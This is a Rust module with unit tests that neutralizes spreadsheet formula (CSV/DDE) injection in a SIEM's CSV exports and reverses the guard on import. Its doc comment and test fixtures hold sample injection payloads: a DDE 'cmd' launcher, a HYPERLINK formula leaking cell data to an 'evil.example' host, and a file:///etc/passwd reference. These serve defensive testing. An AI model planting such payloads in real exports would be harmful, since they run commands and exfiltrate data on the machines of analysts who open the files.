// SPDX-License-Identifier: AGPL-3.0-or-later
//! Spreadsheet-safe CSV cells: the single helper every CSV export uses.
//!
//! This is a SIEM: exported cells carry attacker-controlled log data, rule and
//! source names, notes and audit text. Excel / Sheets / LibreOffice evaluate any
//! cell that starts with `=`, `+`, `-` or `@` (also behind leading whitespace)
//! or with a tab / CR / LF, so a value like `=cmd|'/c calc'!A0` or
//! `=HYPERLINK("https://evil/?"&A1)` runs on the analyst's workstation when they
//! open the export (CSV / formula injection, DDE).
//!
//! Contract:
//! - [`neutralize_formula`] prefixes a single `'` (the "treat as text" marker)
//!   to every such cell. Genuine numbers (`-5`, `-1.25`, `+3e2`) are data and
//!   stay numeric.
//! - Text after an embedded `;`, tab, CR or LF is guarded too when it starts with
//!   `=`, or starts with `+`, `-` or `@` and a marker follows: `(`, `|`, `!` or `#$`,
//!   anywhere up to the next `;`, CR or LF (a tab may be a space in the formula).
//!   Where `;` is the list separator (most of Europe) Excel splits `x;=cmd` into two
//!   cells, and RFC 4180 quoting does not stop it (NAN-6321). Without a marker there
//!   is no function call, DDE link or sheet reference, and log text is full of such
//!   parts: command flags, list bullets, diffs, phone numbers, @names.
//! - A cell that is already `'`-prefixed formula text (`'=x`, `''=x`) gets one
//!   more `'`, so the mapping is injective and [`restore_formula`] (used by CSV
//!   *imports*) can strip exactly the one marker this module added. Import →
//!   export → import therefore round-trips without the prefix accumulating.
//! - [`escape_field`] neutralizes and then applies RFC 4180 quoting (`,` `"`
//!   CR LF). Exports that write through `csv::Writer` (which quotes on its own)
//!   call [`neutralize_formula`] only.
use std::borrow::Cow;

/// Whether `field` (with no guard quotes) would be evaluated as a formula.
fn is_formula_like(field: &str) -> bool {
    if field.starts_with(['\t', '\r', '\n']) {
        return true;
    }
    let trimmed = field.trim_start();
    let Some(first) = trimmed.chars().next() else {
        return false;
    };
    matches!(first, '=' | '+' | '-' | '@') && !is_plain_number(trimmed.trim_end())
}

/// Strict decimal literal: optional sign, digits with an optional fraction,
/// optional exponent. Narrower than `f64::from_str` on purpose (`-inf`, `-NaN`
/// are text to a spreadsheet, so they are neutralized like any other text).
fn is_plain_number(s: &str) -> bool {
    let s = s.strip_prefix(['+', '-']).unwrap_or(s);
    let (mantissa, exponent) = match s.find(['e', 'E']) {
        Some(i) => (&s[..i], Some(&s[i + 1..])),
        None => (s, None),
    };
    let (int, frac) = match mantissa.split_once('.') {
        Some((i, f)) => (i, Some(f)),
        None => (mantissa, None),
    };
    let digits = |p: &str| p.bytes().all(|b| b.is_ascii_digit());
    let mantissa_ok = digits(int)
        && frac.is_none_or(digits)
        && (!int.is_empty() || frac.is_some_and(|f| !f.is_empty()));
    let exponent_ok = exponent.is_none_or(|e| {
        let e = e.strip_prefix(['+', '-']).unwrap_or(e);
        !e.is_empty() && digits(e)
    });
    mantissa_ok && exponent_ok
}

/// Whether [`neutralize_formula`] prefixes `field`: formula text, possibly
/// behind guard quotes this module (or a previous export) already added.
fn needs_guard(field: &str) -> bool {
    is_formula_like(field.trim_start_matches('\''))
}

/// Characters a spreadsheet may split a cell on, whatever the CSV quoting says:
/// `;` is the list separator in most of Europe, and there a quote in the middle
/// of a line no longer protects tabs or line breaks either.
const EMBEDDED_SEPARATORS: [char; 4] = [';', '\t', '\r', '\n'];

/// Separators that end a formula. A tab does not: it may be a space inside one.
const FORMULA_ENDS: [char; 3] = [';', '\r', '\n'];

/// Where the last function call, DDE link or sheet reference marker of `text` is.
fn last_marker(text: &str) -> Option<usize> {
    text.rfind(['(', '|', '!']).max(text.rfind("#$"))
}

/// Whether the text after an embedded separator would start a formula cell that
/// can do harm (see the module contract). `marked`: a marker follows its start.
fn embedded_needs_guard(field: &str, marked: bool) -> bool {
    let core = field.trim_start_matches(|c: char| c.is_whitespace() || c == '"' || c == '\'');
    core.starts_with('=') || (marked && core.starts_with(['+', '-', '@']))
}

/// Rewrite each part of `field` that follows an embedded separator with `edit`
/// (`None` keeps it); `edit` also gets whether a marker follows the part's start.
/// Borrows when nothing changes.
fn map_embedded<'a>(field: &'a str, edit: impl Fn(&str, bool) -> Option<String>) -> Cow<'a, str> {
    if !field.contains(EMBEDDED_SEPARATORS) {
        return Cow::Borrowed(field);
    }
    let mut out = String::with_capacity(field.len() + 4);
    let mut changed = false;
    // One marker lookup per formula, not per part, so many tabs stay linear.
    let (mut start, mut formula_end, mut marker) = (0, 0, None);
    for (i, part) in field.split_inclusive(EMBEDDED_SEPARATORS).enumerate() {
        if start >= formula_end {
            let rest = &field[start..];
            let len = rest.find(FORMULA_ENDS).unwrap_or(rest.len());
            formula_end = start + len + 1;
            marker = last_marker(&rest[..len]).map(|at| start + at);
        }
        let marked = marker.is_some_and(|at| at >= start);
        start += part.len();
        let edited = if i == 0 {
            None
        } else {
            let text = part.strip_suffix(EMBEDDED_SEPARATORS).unwrap_or(part);
            edit(text, marked).map(|new| new + &part[text.len()..])
        };
        changed |= edited.is_some();
        out.push_str(edited.as_deref().unwrap_or(part));
    }
    if changed {
        Cow::Owned(out)
    } else {
        Cow::Borrowed(field)
    }
}

/// Prefix `'` to every part of a cell a spreadsheet would evaluate as a formula:
/// the cell itself, and harmful text after an embedded `;`, tab, CR or LF.
pub fn neutralize_formula(field: &str) -> Cow<'_, str> {
    let safe = map_embedded(field, |part, marked| embedded_needs_guard(part, marked).then(|| format!("'{part}")));
    if needs_guard(field) {
        Cow::Owned(format!("'{safe}"))
    } else {
        safe
    }
}

/// Neutralize formulas, then quote per RFC 4180 when the cell contains `,`,
/// `"`, CR or LF (embedded quotes doubled).
pub fn escape_field(field: &str) -> String {
    let field = neutralize_formula(field);
    if field.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", field.replace('"', "\"\""))
    } else {
        field.into_owned()
    }
}

/// [`escape_field`] that always wraps the cell in quotes.
pub fn escape_field_quoted(field: &str) -> String {
    format!("\"{}\"", neutralize_formula(field).replace('"', "\"\""))
}

/// Inverse of [`neutralize_formula`] for CSV imports (cells already unquoted
/// by the CSV reader): strips the `'` markers an export added, and nothing else.
/// `'hello` and `'-5` are kept verbatim because no export would have produced
/// them from a different value.
pub fn restore_formula(field: &str) -> Cow<'_, str> {
    // The export's steps in reverse: `needs_guard` saw the cell before its embedded
    // parts were guarded, so those guards must go first.
    let cell = map_embedded(field, |part, marked| {
        part.strip_prefix('\'')
            .filter(|rest| embedded_needs_guard(rest, marked))
            .map(str::to_string)
    });
    if !cell.strip_prefix('\'').is_some_and(needs_guard) {
        return cell;
    }
    match cell {
        Cow::Borrowed(cell) => Cow::Borrowed(&cell[1..]),
        Cow::Owned(mut cell) => {
            cell.remove(0);
            Cow::Owned(cell)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const PAYLOADS: &[&str] = &[
        "=cmd|'/c calc'!A0",
        "=HYPERLINK(\"https://evil.example/?\"&A1,\"click\")",
        "@SUM(1+9)*cmd",
        "+1+1",
        "-1+1",
        "-cmd",
        "  =1+1",
        " @SUM(A1)",
        "\tplain",
        "\rplain",
        "-inf",
    ];

    /// `(value, exported)` pairs, shared with `nanosiem-web/src/lib/csv-safe.test.ts`.
    fn embedded_cases() -> Vec<(String, String)> {
        let file: serde_json::Value = serde_json::from_str(include_str!("csv_safe_cases.json")).unwrap();
        let text = |case: &serde_json::Value, key: &str| case[key].as_str().unwrap().to_string();
        file["cases"].as_array().unwrap().iter().map(|c| (text(c, "value"), text(c, "csv"))).collect()
    }

    #[test]
    fn neutralizes_a_formula_after_an_embedded_separator() {
        for (value, want) in embedded_cases() {
            assert_eq!(neutralize_formula(&value), want, "{value:?}");
            assert_eq!(restore_formula(&want), value, "{want:?}");
        }
    }

    #[test]
    fn many_tabs_stay_linear() {
        let value = format!("x{}|", "\t-a".repeat(100_000));
        let exported = neutralize_formula(&value).into_owned();
        assert_eq!(exported, format!("x{}|", "\t'-a".repeat(100_000)));
        assert_eq!(restore_formula(&exported), value);
    }

    #[test]
    fn neutralizes_every_formula_lead() {
        for p in PAYLOADS {
            assert_eq!(neutralize_formula(p), format!("'{p}"), "{p:?}");
            let escaped = escape_field(p);
            assert!(escaped.trim_start_matches('"').starts_with('\''), "{p:?} -> {escaped:?}");
            assert!(escape_field_quoted(p).starts_with("\"'"), "{p:?}");
        }
    }

    #[test]
    fn keeps_plain_text_and_numbers() {
        for v in ["", "ordinary", "Palo Alto", "a-b", "x=1", "-5", "-1.25", "+3e2", " -7 ", "-.5", "1e-3", "'hello", "'-5"] {
            assert_eq!(neutralize_formula(v), v, "{v:?}");
        }
        for v in ["-", "+", "-.", "-1e", "-5+3", "-1.2.3"] {
            assert_eq!(neutralize_formula(v), format!("'{v}"), "{v:?}");
        }
    }

    #[test]
    fn rfc4180_quoting() {
        assert_eq!(escape_field("a,\"b\""), "\"a,\"\"b\"\"\"");
        assert_eq!(escape_field("line\r\nnext"), "\"line\r\nnext\"");
        assert_eq!(escape_field("=a,b"), "\"'=a,b\"");
        assert_eq!(escape_field_quoted("plain"), "\"plain\"");
    }

    #[test]
    fn restore_inverts_neutralize_without_accumulating() {
        let mut all: Vec<String> = PAYLOADS.iter().map(|s| s.to_string()).collect();
        all.extend(embedded_cases().into_iter().flat_map(|(a, b)| [a, b]));
        all.extend(["'=x", "''=x", "' =x", "'hello", "'-5", "-5", "plain", "'", "''"].map(String::from));
        // Spaces before an embedded separator: both guards are added.
        all.extend(
            [" \n=1+1", " \t-1\t-cmd|'/C calc'!A0", " \t+'file:///etc/passwd'#$a.A1"].map(String::from),
        );
        for v in &all {
            let exported = neutralize_formula(v).into_owned();
            assert_eq!(restore_formula(&exported), v.as_str(), "round trip {v:?} via {exported:?}");
            // A second export of the restored value is byte-identical: no growth.
            assert_eq!(neutralize_formula(&restore_formula(&exported)), exported, "{v:?}");
        }
    }

    #[test]
    fn restore_inverts_neutralize_on_random_cells() {
        const PIECES: [&str; 17] =
            [" ", "\t", "\r", "\n", ";", "'", "\"", "=", "+", "-", "@", "(", "|", "!", "#$", "1", "a"];
        // SplitMix64 with a fixed seed: the same cells on every run.
        let mut state = 6321_u64;
        let mut next = |bound: usize| {
            state = state.wrapping_add(0x9E37_79B9_7F4A_7C15);
            let mut z = state;
            z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
            z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
            ((z ^ (z >> 31)) % bound as u64) as usize
        };
        for _ in 0..100_000 {
            let cell: String = (0..next(11)).map(|_| PIECES[next(PIECES.len())]).collect();
            let mut value = cell.clone();
            for cycle in 1..=2 {
                let exported = neutralize_formula(&value).into_owned();
                value = restore_formula(&exported).into_owned();
                assert_eq!(value, cell, "cycle {cycle} via {exported:?}");
            }
        }
    }

    #[test]
    fn restore_borrows_when_nothing_is_copied() {
        for v in ["plain", "a;b", "'hello", "'=x", "'\tplain"] {
            assert!(matches!(restore_formula(v), Cow::Borrowed(_)), "{v:?}");
        }
    }

    #[test]
    fn restore_leaves_unguarded_quotes_alone() {
        assert_eq!(restore_formula("'hello"), "'hello");
        assert_eq!(restore_formula("'-5"), "'-5");
        assert_eq!(restore_formula("'=x"), "=x");
        assert_eq!(restore_formula("''=x"), "'=x");
    }
}
